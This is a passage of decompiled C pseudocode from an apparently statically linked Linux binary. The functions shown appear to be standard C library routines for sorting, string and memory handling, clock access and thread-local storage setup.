      if (uVar4 != 0x40) {
        uVar5 = (ulong)uVar4;
      }
    }
    iVar3 = (int)uVar5;
    lVar7 = lVar7 + 1;
    FUN_00404ad0(&local_3d0,uVar5);
    param_5 = param_5 + iVar3;
    param_6 = 0;
    param_1 = lVar6;
  }
  if (param_6 != 0) {
    return;
  }
LAB_00404cc2:
  FUN_004049f3(param_2,local_3c0,(int)lVar7);
  FUN_00404b12(param_1,param_2,param_3,param_5,param_7);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00404d42 @ 00404d42
// ---------------------------------------------------------

void FUN_00404d42(ulong param_1,long param_2,ulong param_3,undefined8 param_4)

{
  long lVar1;
  int iVar2;
  uint uVar3;
  ulong uVar4;
  undefined8 extraout_RDX;
  undefined8 extraout_RDX_00;
  undefined8 uVar5;
  ulong uVar6;
  ulong *puVar7;
  int iVar8;
  ulong uVar9;
  ulong uVar10;
  ulong local_348;
  ulong local_340;
  ulong local_338 [97];
  
  uVar6 = param_2 * param_3;
  local_348 = 1;
  local_340 = 0;
  if (uVar6 == 0) {
    return;
  }
  local_338[1] = param_3;
  uVar9 = uVar6 - param_3;
  local_338[0] = param_3;
  uVar10 = param_1 + uVar9;
  puVar7 = local_338;
  do {
    uVar4 = puVar7[1] + *puVar7 + param_3;
    puVar7[2] = uVar4;
    puVar7 = puVar7 + 1;
  } while (uVar4 <= uVar6 && uVar6 - uVar4 != 0);
  iVar8 = 1;
  for (; param_1 < uVar10; param_1 = param_1 + param_3) {
    if (((uint)local_348 & 3) == 3) {
      FUN_00404b12(param_1,param_3,param_4,iVar8,local_338);
      FUN_00404ad0(&local_348,2);
      iVar8 = iVar8 + 2;
    }
    else {
      iVar2 = iVar8 + -1;
      if (local_338[iVar2] < uVar9) {
        FUN_00404b12(param_1,param_3,param_4,iVar8,local_338);
      }
      else {
        FUN_00404bd1(param_1,param_3,param_4,&local_348,iVar8,0,local_338);
      }
      if (iVar8 == 1) {
        iVar8 = 0;
        FUN_00404a8f(&local_348,1);
      }
      else {
        iVar8 = 1;
        FUN_00404a8f(&local_348,iVar2);
      }
    }
    local_348 = local_348 | 1;
    uVar9 = uVar9 - param_3;
  }
  FUN_00404bd1(param_1,param_3,param_4,&local_348,iVar8,0,local_338);
  uVar5 = extraout_RDX;
  do {
    if (iVar8 == 1) {
      if ((local_348 == 1) && (local_340 == 0)) {
        return;
      }
LAB_00404ebb:
      uVar6 = 0;
      if (local_348 - 1 != 0) {
        for (; (local_348 - 1 >> uVar6 & 1) == 0; uVar6 = uVar6 + 1) {
        }
      }
      uVar10 = uVar6 & 0xffffffff;
      if ((int)uVar6 == 0) {
        lVar1 = 0;
        if (local_340 != 0) {
          for (; (local_340 >> lVar1 & 1) == 0; lVar1 = lVar1 + 1) {
          }
        }
        uVar3 = (int)lVar1 + 0x40;
        if (uVar3 != 0x40) {
          uVar10 = (ulong)uVar3;
        }
      }
      iVar2 = (int)uVar10 + iVar8;
      FUN_00404ad0(&local_348,uVar10);
      uVar5 = extraout_RDX_00;
    }
    else {
      if (iVar8 < 2) goto LAB_00404ebb;
      iVar2 = iVar8 + -2;
      FUN_00404a8f(&local_348,2,uVar5);
      local_348 = local_348 ^ 7;
      FUN_00404ad0(&local_348,1);
      FUN_00404bd1(param_1 - (param_3 + local_338[iVar2]),param_3,param_4,&local_348,iVar8 + -1,1,
                   local_338);
      FUN_00404a8f(&local_348,1);
      local_348 = local_348 | 1;
      FUN_00404bd1(param_1 + -param_3,param_3,param_4,&local_348,iVar2,1,local_338);
      uVar5 = 0x404f1f;
    }
    param_1 = param_1 + -param_3;
    iVar8 = iVar2;
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00404fc6 @ 00404fc6
// ---------------------------------------------------------

void FUN_00404fc6(long param_1,long *param_2,undefined4 param_3,undefined8 param_4)

{
  undefined4 local_100 [2];
  long local_f8;
  long local_f0;
  long local_a8;
  undefined4 local_74;
  long local_38;
  
  local_100[0] = 0;
  if (param_1 < 0) {
    local_f0 = -1;
  }
  else {
    local_f0 = param_1 + 0x7fffffffffffffff;
  }
  local_74 = 0xffffffff;
  local_f8 = param_1;
  local_a8 = param_1;
  FUN_00406430(local_100,0);
  FUN_00405e70(local_100,param_3,1,param_4);
  if (param_2 != (long *)0x0) {
    *param_2 = param_1 + (local_f8 - local_f0) + local_38;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040506b @ 0040506b
// ---------------------------------------------------------

void FUN_0040506b(void)

{
  FUN_00404fc6();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405083 @ 00405083
// ---------------------------------------------------------

void FUN_00405083(void)

{
  FUN_00404fc6();
  return;
}


// ---------------------------------------------------------
// Function: FUN_004050b0 @ 004050b0
// ---------------------------------------------------------

ulong * FUN_004050b0(ulong *param_1,byte param_2,ulong param_3)

{
  ulong uVar1;
  ulong *puVar2;
  uint uVar3;
  
  uVar1 = (ulong)param_1 & 7;
  while (uVar1 != 0) {
    if (param_3 == 0) {
      return (ulong *)0x0;
    }
    if (param_2 == (byte)*param_1) {
      return param_1;
    }
    param_1 = (ulong *)((long)param_1 + 1);
    param_3 = param_3 - 1;
    uVar1 = (ulong)param_1 & 7;
  }
  puVar2 = (ulong *)0x0;
  if ((param_3 == 0) || (puVar2 = param_1, param_2 == (byte)*param_1)) {
    return puVar2;
  }
  uVar3 = (uint)param_2;
  if ((7 < param_3) &&
     (uVar1 = (long)(int)uVar3 * 0x101010101010101 ^ *param_1,
     (uVar1 + 0xfefefefefefefeff & ~uVar1 & 0x8080808080808080) == 0)) {
    do {
      param_3 = param_3 - 8;
      param_1 = param_1 + 1;
      if (param_3 < 8) {
        if (param_3 == 0) {
          return (ulong *)0x0;
        }
        break;
      }
      uVar1 = (long)(int)uVar3 * 0x101010101010101 ^ *param_1;
    } while ((~uVar1 & uVar1 + 0xfefefefefefefeff & 0x8080808080808080) == 0);
    if (uVar3 == (byte)*param_1) {
      return param_1;
    }
  }
  puVar2 = (ulong *)(param_3 + (long)param_1);
  do {
    param_1 = (ulong *)((long)param_1 + 1);
    if (puVar2 == param_1) {
      return (ulong *)0x0;
    }
  } while (uVar3 != *(byte *)param_1);
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_004051c0 @ 004051c0
// ---------------------------------------------------------

int FUN_004051c0(byte *param_1,byte *param_2,long param_3)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  
  if (param_3 == 0) {
    return 0;
  }
  bVar1 = *param_1;
  bVar2 = *param_2;
  if (bVar2 == bVar1) {
    pbVar3 = param_1 + param_3;
    do {
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
      if (param_1 == pbVar3) {
        return 0;
      }
      bVar1 = *param_1;
      bVar2 = *param_2;
    } while (bVar1 == bVar2);
  }
  return (uint)bVar1 - (uint)bVar2;
}


// ---------------------------------------------------------
// Function: FUN_00405200 @ 00405200
// ---------------------------------------------------------

char * FUN_00405200(undefined8 param_1,char param_2)

{
  char *pcVar1;
  
  pcVar1 = (char *)FUN_00405220();
  if (*pcVar1 != param_2) {
    pcVar1 = (char *)0x0;
  }
  return pcVar1;
}


// ---------------------------------------------------------
// Function: FUN_00405220 @ 00405220
// ---------------------------------------------------------

ulong * FUN_00405220(ulong *param_1,byte param_2)

{
  byte bVar1;
  ulong uVar2;
  long lVar3;
  ulong uVar4;
  uint uVar5;
  
  if (param_2 == 0) {
    lVar3 = FUN_00405330();
    return (ulong *)(lVar3 + (long)param_1);
  }
  uVar5 = (uint)param_2;
  if (((ulong)param_1 & 7) == 0) {
LAB_0040526c:
    uVar2 = *param_1;
    uVar4 = (long)(int)uVar5 * 0x101010101010101 ^ uVar2;
    for (uVar2 = uVar2 + 0xfefefefefefefeff & ~uVar2 | ~uVar4 & uVar4 + 0xfefefefefefefeff;
        (uVar2 & 0x8080808080808080) == 0;
        uVar2 = uVar2 + 0xfefefefefefefeff & ~uVar2 | ~uVar4 & uVar4 + 0xfefefefefefefeff) {
      param_1 = param_1 + 1;
      uVar2 = *param_1;
      uVar4 = (long)(int)uVar5 * 0x101010101010101 ^ uVar2;
    }
    bVar1 = (byte)*param_1;
    while ((bVar1 != 0 && (uVar5 != bVar1))) {
      param_1 = (ulong *)((long)param_1 + 1);
      bVar1 = *(byte *)param_1;
    }
  }
  else {
    bVar1 = (byte)*param_1;
    while ((bVar1 != 0 && (uVar5 != bVar1))) {
      param_1 = (ulong *)((long)param_1 + 1);
      if (((ulong)param_1 & 7) == 0) goto LAB_0040526c;
      bVar1 = *(byte *)param_1;
    }
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00405320 @ 00405320
// ---------------------------------------------------------

undefined8 FUN_00405320(undefined8 param_1)

{
  FUN_004087f0();
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00405330 @ 00405330
// ---------------------------------------------------------

long FUN_00405330(ulong *param_1)

{
  char cVar1;
  ulong *puVar2;
  ulong uVar3;
  
  puVar2 = param_1;
  if (((ulong)param_1 & 7) == 0) {
LAB_0040534d:
    uVar3 = ~*puVar2 & *puVar2 + 0xfefefefefefefeff;
    while ((uVar3 & 0x8080808080808080) == 0) {
      puVar2 = puVar2 + 1;
      uVar3 = ~*puVar2 & *puVar2 + 0xfefefefefefefeff;
    }
    cVar1 = (char)*puVar2;
    while (cVar1 != '\0') {
      puVar2 = (ulong *)((long)puVar2 + 1);
      cVar1 = *(char *)puVar2;
    }
  }
  else {
    if ((char)*param_1 == '\0') {
      return 0;
    }
    do {
      puVar2 = (ulong *)((long)puVar2 + 1);
      if (((ulong)puVar2 & 7) == 0) goto LAB_0040534d;
    } while (*(char *)puVar2 != '\0');
  }
  return (long)puVar2 - (long)param_1;
}


// ---------------------------------------------------------
// Function: FUN_004053c0 @ 004053c0
// ---------------------------------------------------------

int FUN_004053c0(byte *param_1,byte *param_2,long param_3)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  
  iVar4 = 0;
  if (param_3 != 0) {
    bVar1 = *param_1;
    uVar3 = (uint)bVar1;
    bVar2 = *param_2;
    uVar5 = (uint)bVar2;
    if (bVar1 == 0) {
LAB_00405420:
      uVar3 = 0;
    }
    else {
      param_3 = param_3 + -1;
      if ((param_3 != 0 && bVar2 != 0) && (bVar1 == bVar2)) {
        do {
          param_1 = param_1 + 1;
          bVar1 = *param_1;
          uVar3 = (uint)bVar1;
          param_3 = param_3 + -1;
          bVar2 = param_2[1];
          uVar5 = (uint)bVar2;
          if (bVar1 == 0) goto LAB_00405420;
        } while ((bVar2 != 0 && bVar1 == bVar2) && (param_2 = param_2 + 1, param_3 != 0));
      }
    }
    iVar4 = uVar3 - uVar5;
  }
  return iVar4;
}


// ---------------------------------------------------------
// Function: FUN_00405430 @ 00405430
// ---------------------------------------------------------

long FUN_00405430(long param_1,long param_2)

{
  long lVar1;
  
  lVar1 = FUN_004050b0(param_1,0,param_2);
  if (lVar1 != 0) {
    param_2 = lVar1 - param_1;
  }
  return param_2;
}


// ---------------------------------------------------------
// Function: FUN_00405460 @ 00405460
// ---------------------------------------------------------

char * FUN_00405460(char *param_1,byte *param_2)

{
  char cVar1;
  byte bVar2;
  byte bVar3;
  char *pcVar4;
  int iVar5;
  char *pcVar6;
  ulong uVar7;
  ulong uVar8;
  ulong uVar9;
  ulong uVar10;
  ulong uVar11;
  ulong uVar12;
  ulong uVar13;
  ulong uVar14;
  ulong local_878;
  ulong local_870;
  ulong local_858 [5];
  ulong auStack_830 [256];
  
  uVar13 = 0;
  local_858[0] = 0;
  local_858[1] = 0;
  local_858[2] = 0;
  local_858[3] = 0;
  if (*param_2 != 0) {
    cVar1 = *param_1;
    bVar3 = *param_2;
    while( true ) {
      if (cVar1 == '\0') {
        return (char *)0x0;
      }
      uVar13 = uVar13 + 1;
      local_858[(ulong)bVar3 + 4] = uVar13;
      bVar2 = param_2[uVar13];
      local_858[bVar3 >> 6] = local_858[bVar3 >> 6] | 1L << (bVar3 & 0x3f);
      if (bVar2 == 0) break;
      cVar1 = param_1[uVar13];
      bVar3 = bVar2;
    }
    uVar12 = 1;
    uVar10 = 1;
    uVar8 = 0;
    uVar14 = 0xffffffffffffffff;
LAB_00405510:
    uVar11 = uVar8 + uVar10;
    uVar7 = uVar8;
    if (uVar8 + uVar10 < uVar13) {
      do {
        uVar8 = uVar11;
        if (param_2[uVar10 + uVar14] == param_2[uVar8]) {
          if (uVar10 != uVar12) goto code_r0x004057b9;
        }
        else {
          if (param_2[uVar10 + uVar14] <= param_2[uVar8]) {
            uVar12 = 1;
            uVar10 = 1;
            uVar8 = uVar7 + 1;
            uVar14 = uVar7;
            goto LAB_00405510;
          }
          uVar12 = uVar8 - uVar14;
        }
        uVar10 = 1;
        uVar11 = uVar8 + 1;
        uVar7 = uVar8;
        if (uVar13 <= uVar8 + 1) break;
      } while( true );
    }
    local_878 = 1;
    uVar11 = 1;
    uVar8 = 0;
    uVar10 = 0xffffffffffffffff;
LAB_00405568:
    uVar7 = uVar8 + uVar11;
    uVar9 = uVar8;
    if (uVar8 + uVar11 < uVar13) {
      do {
        uVar8 = uVar7;
        if (param_2[uVar11 + uVar10] == param_2[uVar8]) {
          if (uVar11 != local_878) goto code_r0x004057d3;
        }
        else {
          if (param_2[uVar8] <= param_2[uVar11 + uVar10]) {
            local_878 = 1;
            uVar11 = 1;
            uVar8 = uVar9 + 1;
            uVar10 = uVar9;
            goto LAB_00405568;
          }
          local_878 = uVar8 - uVar10;
        }
        uVar11 = 1;
        uVar7 = uVar8 + 1;
        uVar9 = uVar8;
        if (uVar13 <= uVar8 + 1) break;
      } while( true );
    }
    uVar8 = uVar10 + 1;
    if (uVar10 + 1 <= uVar14 + 1) {
      uVar8 = uVar14 + 1;
      uVar10 = uVar14;
      local_878 = uVar12;
    }
    goto LAB_004055ba;
  }
  uVar8 = 0;
  uVar10 = 0xffffffffffffffff;
  local_878 = 1;
LAB_004055ba:
  iVar5 = FUN_004051c0(param_2,param_2 + local_878,uVar8);
  local_870 = uVar13 - local_878;
  if (iVar5 != 0) {
    local_870 = 0;
    local_878 = (uVar13 - 1) - uVar10;
    if (local_878 < uVar10) {
      local_878 = uVar10;
    }
    local_878 = local_878 + 1;
  }
  pcVar6 = param_1;
  uVar14 = 0;
LAB_00405630:
  uVar12 = (long)pcVar6 - (long)param_1;
  pcVar4 = pcVar6;
joined_r0x00405639:
  pcVar6 = pcVar4;
  if (uVar12 < uVar13) {
    pcVar6 = (char *)FUN_004050b0(pcVar4,0,uVar13 | 0x3f);
    if (pcVar6 == (char *)0x0) {
      pcVar6 = pcVar4 + (uVar13 | 0x3f);
    }
    else if ((ulong)((long)pcVar6 - (long)param_1) < uVar13) {
      return (char *)0x0;
    }
  }
  bVar3 = param_1[uVar13 - 1];
  if ((local_858[bVar3 >> 6] >> ((ulong)bVar3 & 0x3f) & 1) == 0) goto LAB_004056e8;
  uVar12 = uVar13 - local_858[(ulong)bVar3 + 4];
  if (uVar12 == 0) {
    uVar12 = uVar8;
    if (uVar8 <= uVar14) {
      uVar12 = uVar14;
    }
    if (param_2[uVar12] == 0) {
LAB_0040572a:
      if (uVar8 <= uVar14) {
        return param_1;
      }
      uVar12 = uVar10;
      if (param_1[uVar10] == param_2[uVar10]) {
        do {
          if (uVar12 <= uVar14) {
            return param_1;
          }
          uVar12 = uVar12 - 1;
        } while (param_2[uVar12] == param_1[uVar12]);
      }
      param_1 = param_1 + local_878;
      uVar14 = local_870;
      goto LAB_00405630;
    }
    if (param_1[uVar12] == param_2[uVar12]) {
      do {
        uVar12 = uVar12 + 1;
        if (param_2[uVar12] == 0) goto LAB_0040572a;
      } while (param_2[uVar12] == param_1[uVar12]);
    }
    uVar12 = uVar12 - uVar10;
  }
  else if ((local_870 != 0 && uVar14 != 0) && (uVar12 < local_878)) {
    uVar12 = uVar13 - local_878;
  }
  param_1 = param_1 + uVar12;
  uVar14 = 0;
  uVar12 = (long)pcVar6 - (long)param_1;
  pcVar4 = pcVar6;
  goto joined_r0x00405639;
code_r0x004057b9:
  uVar10 = uVar10 + 1;
  uVar8 = uVar7;
  goto LAB_00405510;
code_r0x004057d3:
  uVar11 = uVar11 + 1;
  uVar8 = uVar9;
  goto LAB_00405568;
LAB_004056e8:
  param_1 = param_1 + uVar13;
  uVar14 = 0;
  goto LAB_00405630;
}


// ---------------------------------------------------------
// Function: FUN_00405810 @ 00405810
// ---------------------------------------------------------

uint * FUN_00405810(uint *param_1,uint *param_2)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  uint *puVar4;
  byte *pbVar5;
  uint uVar6;
  
  if ((byte)*param_2 == 0) {
    return param_1;
  }
  puVar4 = (uint *)FUN_00405200(param_1,(int)(char)(byte)*param_2);
  if (puVar4 != (uint *)0x0) {
    bVar1 = *(byte *)((long)param_2 + 1);
    if (bVar1 == 0) {
      return puVar4;
    }
    bVar2 = *(byte *)((long)puVar4 + 1);
    if (bVar2 != 0) {
      if (*(byte *)((long)param_2 + 2) == 0) {
        pbVar5 = (byte *)((long)puVar4 + 1);
        uVar6 = (uint)CONCAT11((byte)*puVar4,bVar2);
        do {
          if (CONCAT11((byte)*param_2,bVar1) == (short)uVar6) {
            return (uint *)(pbVar5 + -1);
          }
          pbVar5 = pbVar5 + 1;
          uVar6 = uVar6 << 8 | (uint)*pbVar5;
        } while (*pbVar5 != 0);
      }
      else if (*(byte *)((long)puVar4 + 2) != 0) {
        if (*(byte *)((long)param_2 + 3) == 0) {
          pbVar5 = (byte *)((long)puVar4 + 2);
          uVar6 = (uint)bVar2 << 0x10 | (uint)*(byte *)((long)puVar4 + 2) << 8 |
                  (uint)(byte)*puVar4 << 0x18;
          do {
            if (((uint)bVar1 << 0x10 | (uint)*(byte *)((long)param_2 + 2) << 8 |
                (uint)(byte)*param_2 << 0x18) == uVar6) {
              return (uint *)(pbVar5 + -2);
            }
            pbVar5 = pbVar5 + 1;
            uVar6 = (uVar6 | *pbVar5) << 8;
          } while (*pbVar5 != 0);
        }
        else if (*(byte *)((long)puVar4 + 3) != 0) {
          if ((byte)param_2[1] != 0) {
            puVar4 = (uint *)FUN_00405460(puVar4,param_2);
            return puVar4;
          }
          uVar6 = *puVar4;
          uVar3 = *param_2;
          pbVar5 = (byte *)((long)puVar4 + 3);
          uVar6 = uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18;
          do {
            if ((uVar3 >> 0x18 | (uVar3 & 0xff0000) >> 8 | (uVar3 & 0xff00) << 8 | uVar3 << 0x18) ==
                uVar6) {
              return (uint *)(pbVar5 + -3);
            }
            pbVar5 = pbVar5 + 1;
            uVar6 = uVar6 << 8 | (uint)*pbVar5;
          } while (*pbVar5 != 0);
        }
      }
    }
  }
  return (uint *)0x0;
}


// ---------------------------------------------------------
// Function: FUN_00405953 @ 00405953
// ---------------------------------------------------------

undefined8 * FUN_00405953(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  ulong uVar2;
  uint uVar3;
  
  puVar1 = param_1;
  if (7 < param_3) {
    uVar2 = (ulong)param_1 & 7;
    while (uVar2 != 0) {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      param_3 = param_3 - 1;
      uVar2 = (ulong)((long)param_1 + 1) & 7;
      param_1 = (undefined8 *)((long)param_1 + 1);
      param_2 = (undefined8 *)((long)param_2 + 1);
    }
  }
  for (uVar2 = param_3 >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
    *param_1 = *param_2;
    param_2 = param_2 + 1;
    param_1 = param_1 + 1;
  }
  uVar3 = (uint)param_3 & 7;
  if ((param_3 & 7) != 0) {
    do {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      uVar3 = uVar3 - 1;
      param_2 = (undefined8 *)((long)param_2 + 1);
      param_1 = (undefined8 *)((long)param_1 + 1);
    } while (uVar3 != 0);
  }
  return puVar1;
}


// ---------------------------------------------------------
// Function: FUN_00405985 @ 00405985
// ---------------------------------------------------------

byte * FUN_00405985(byte *param_1,byte param_2,ulong param_3)

{
  long lVar1;
  uint uVar2;
  ulong uVar3;
  byte *pbVar4;
  
  lVar1 = (ulong)param_2 * 0x101010101010101;
  uVar2 = (uint)param_3;
  if (param_3 < 0x7f) {
    if (uVar2 != 0) {
      *param_1 = param_2;
      param_1[param_3 - 1] = param_2;
      if (2 < uVar2) {
        *(short *)(param_1 + 1) = (short)lVar1;
        *(short *)(param_1 + (param_3 - 3)) = (short)lVar1;
        if (6 < uVar2) {
          *(int *)(param_1 + 3) = (int)lVar1;
          *(int *)(param_1 + (param_3 - 7)) = (int)lVar1;
          if (0xe < uVar2) {
            *(long *)(param_1 + 7) = lVar1;
            *(long *)(param_1 + (param_3 - 0xf)) = lVar1;
            if (0x1e < uVar2) {
              *(long *)(param_1 + 0xf) = lVar1;
              *(long *)(param_1 + 0x17) = lVar1;
              *(long *)(param_1 + (param_3 - 0x1f)) = lVar1;
              *(long *)(param_1 + (param_3 - 0x17)) = lVar1;
              if (0x3e < uVar2) {
                *(long *)(param_1 + 0x1f) = lVar1;
                *(long *)(param_1 + 0x27) = lVar1;
                *(long *)(param_1 + 0x2f) = lVar1;
                *(long *)(param_1 + 0x37) = lVar1;
                *(long *)(param_1 + (param_3 - 0x3f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x37)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x2f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x27)) = lVar1;
              }
            }
          }
        }
      }
    }
    return param_1;
  }
  *(long *)(param_1 + (param_3 - 8)) = lVar1;
  pbVar4 = param_1;
  if (((ulong)param_1 & 0xf) != 0) {
    uVar3 = (ulong)(-(int)param_1 & 0xf);
    *(long *)param_1 = lVar1;
    *(long *)(param_1 + 8) = lVar1;
    param_3 = param_3 - uVar3;
    pbVar4 = param_1 + uVar3;
  }
  for (param_3 = param_3 >> 3; param_3 != 0; param_3 = param_3 - 1) {
    *(long *)pbVar4 = lVar1;
    pbVar4 = pbVar4 + 8;
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_00405a49 @ 00405a49
// ---------------------------------------------------------

void FUN_00405a49(void)

{
  FUN_004067cd();
  return;
}


// ---------------------------------------------------------
// Function: thunk_FUN_00405a49 @ 00405a50
// ---------------------------------------------------------

void thunk_FUN_00405a49(void)

{
  FUN_004067cd();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405a55 @ 00405a55
// ---------------------------------------------------------

void FUN_00405a55(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405a56 @ 00405a56
// ---------------------------------------------------------

void FUN_00405a56(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  *param_1 = param_2;
  param_1[1] = param_3;
  FUN_00405a55();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405a62 @ 00405a62
// ---------------------------------------------------------

undefined8 FUN_00405a62(undefined8 *param_1,int param_2)

{
  undefined8 uVar1;
  undefined8 uStack_18;
  
  FUN_00405a55();
  if (param_2 != 0) {
                    /* WARNING: Could not recover jumptable at 0x00405a80. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    uVar1 = (*(code *)*param_1)(param_1[1]);
    return uVar1;
  }
  return uStack_18;
}


// ---------------------------------------------------------
// Function: FUN_00405a86 @ 00405a86
// ---------------------------------------------------------

undefined8 FUN_00405a86(uint param_1,undefined4 *param_2)

{
  long lVar1;
  undefined8 uVar2;
  long *in_FS_OFFSET;
  
  uVar2 = 0x16;
  if (param_1 < 3) {
    lVar1 = *in_FS_OFFSET;
    if (param_2 != (undefined4 *)0x0) {
      *param_2 = *(undefined4 *)(lVar1 + 0x4c);
    }
    *(uint *)(lVar1 + 0x4c) = param_1;
    uVar2 = 0;
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_00405aa9 @ 00405aa9
// ---------------------------------------------------------

undefined1  [16] FUN_00405aa9(undefined4 param_1,undefined8 param_2)

{
  code *pcVar1;
  code *UNRECOVERED_JUMPTABLE;
  undefined1 auVar2 [16];
  undefined8 uStack_18;
  
  UNRECOVERED_JUMPTABLE = (code *)FUN_00406520("LINUX_2.6","__vdso_clock_gettime");
  LOCK();
  pcVar1 = UNRECOVERED_JUMPTABLE;
  if ((code *)PTR_FUN_0060b210 != FUN_00405aa9) {
    pcVar1 = (code *)PTR_FUN_0060b210;
  }
  PTR_FUN_0060b210 = pcVar1;
  UNLOCK();
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    auVar2._8_8_ = uStack_18;
    auVar2._0_8_ = 0xffffffda;
    return auVar2;
  }
                    /* WARNING: Could not recover jumptable at 0x00405ae1. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  auVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2,UNRECOVERED_JUMPTABLE,uStack_18);
  return auVar2;
}


// ---------------------------------------------------------
// Function: FUN_00405aec @ 00405aec
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00405b2a) */
/* WARNING: Removing unreachable block (ram,0x00405b35) */

undefined1  [16] FUN_00405aec(void)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_18;
  
  if (PTR_FUN_0060b210 == (undefined *)0x0) {
LAB_00405b15:
    syscall();
    uVar2 = 0xe4;
  }
  else {
    uVar1 = (*(code *)PTR_FUN_0060b210)();
    if ((int)uVar1 == 0) goto LAB_00405b57;
    uVar2 = 0xffffffffffffffea;
    if ((int)uVar1 != -0x16) goto LAB_00405b15;
  }
  uVar1 = FUN_00400d00(uVar2);
LAB_00405b57:
  auVar3._8_8_ = uStack_18;
  auVar3._0_8_ = uVar1;
  return auVar3;
}


// ---------------------------------------------------------
// Function: FUN_00405b5b @ 00405b5b
// ---------------------------------------------------------

undefined1  [16] FUN_00405b5b(int param_1)

{
  long lVar1;
  undefined4 *puVar2;
  undefined1 auVar3 [16];
  undefined4 local_28 [6];
  long local_10;
  
  puVar2 = local_28;
  for (lVar1 = 8; lVar1 != 0; lVar1 = lVar1 + -1) {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
  }
  syscall();
  auVar3._0_4_ = (uint)(local_10 != 0) + param_1;
  auVar3._4_4_ = 0;
  auVar3._8_8_ = local_28;
  return auVar3;
}


// ---------------------------------------------------------
// Function: FUN_00405b9b @ 00405b9b
// ---------------------------------------------------------

void FUN_00405b9b(void)

{
  int iVar1;
  long lVar2;
  
  iVar1 = FUN_00402cba();
  iVar1 = thunk_FUN_00405a49(3,(long)iVar1,0,0,0,0);
  lVar2 = (long)iVar1;
  if (iVar1 == -4) {
    lVar2 = 0;
  }
  FUN_00400d00(lVar2);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00405bd9 @ 00405bd9
// ---------------------------------------------------------

bool FUN_00405bd9(uint param_1)

{
  return (param_1 | 0x20) - 0x61 < 0x1a || param_1 - 0x30 < 10;
}


// ---------------------------------------------------------
// Function: FUN_00405bfa @ 00405bfa
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 FUN_00405bfa(long param_1)

{
  int iVar1;
  undefined8 uVar2;
  
  *(long *)param_1 = param_1;
  iVar1 = FUN_004089e7();
  uVar2 = 0xffffffff;
  if (-1 < iVar1) {
    if (iVar1 == 0) {
      _DAT_0060bf40 = 1;
    }
    syscall();
    *(undefined4 *)(param_1 + 0x38) = 0xda;
    *(undefined **)(param_1 + 200) = &DAT_0060bf80;
    uVar2 = 0;
    *(long *)(param_1 + 0xa8) = param_1 + 0xa8;
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_00405c46 @ 00405c46
// ---------------------------------------------------------

undefined1  [16] FUN_00405c46(undefined8 *param_1)

{
  long lVar1;
  undefined8 uVar2;
  ulong uVar3;
  undefined8 *puVar4;
  long *plVar5;
  undefined1 auVar6 [16];
  undefined8 uStack_28;
  
  uVar3 = -DAT_0060bf68 & (long)param_1 + DAT_0060bf60 + -0x118;
  plVar5 = param_1 + 1;
  for (puVar4 = DAT_0060bf58; puVar4 != (undefined8 *)0x0; puVar4 = (undefined8 *)*puVar4) {
    lVar1 = puVar4[5];
    uVar2 = puVar4[2];
    *plVar5 = uVar3 - lVar1;
    FUN_00405953(uVar3 - lVar1,puVar4[1],uVar2);
    plVar5 = plVar5 + 1;
  }
  *param_1 = DAT_0060bf70;
  *(undefined8 **)(uVar3 + 0x110) = param_1;
  *(undefined8 **)(uVar3 + 8) = param_1;
  auVar6._8_8_ = uStack_28;
  auVar6._0_8_ = uVar3;
  return auVar6;
}


// ---------------------------------------------------------
// Function: FUN_00405cc2 @ 00405cc2
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00405cf9) */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 FUN_00405cc2(long param_1)

{
  uint uVar1;
  int iVar2;
  uint *puVar3;
  undefined8 uVar4;
  long lVar5;
  uint *puVar6;
  ulong uVar7;
  long lVar8;
  undefined *puVar9;
  ulong in_R8;
  uint *puVar10;
  undefined8 uStack_8;
  
  puVar10 = *(uint **)(param_1 + 0x18);
  lVar5 = 0;
  puVar3 = (uint *)0x0;
  puVar6 = puVar10;
  for (lVar8 = *(long *)(param_1 + 0x28); lVar8 != 0; lVar8 = lVar8 + -1) {
    uVar1 = *puVar6;
    in_R8 = (ulong)uVar1;
    if (uVar1 == 6) {
      lVar5 = (long)puVar10 - *(long *)(puVar6 + 4);
    }
    else if ((uVar1 != 2) && (uVar1 == 7)) {
      puVar3 = puVar6;
    }
    puVar6 = (uint *)((long)puVar6 + *(long *)(param_1 + 0x20));
  }
  if (puVar3 != (uint *)0x0) {
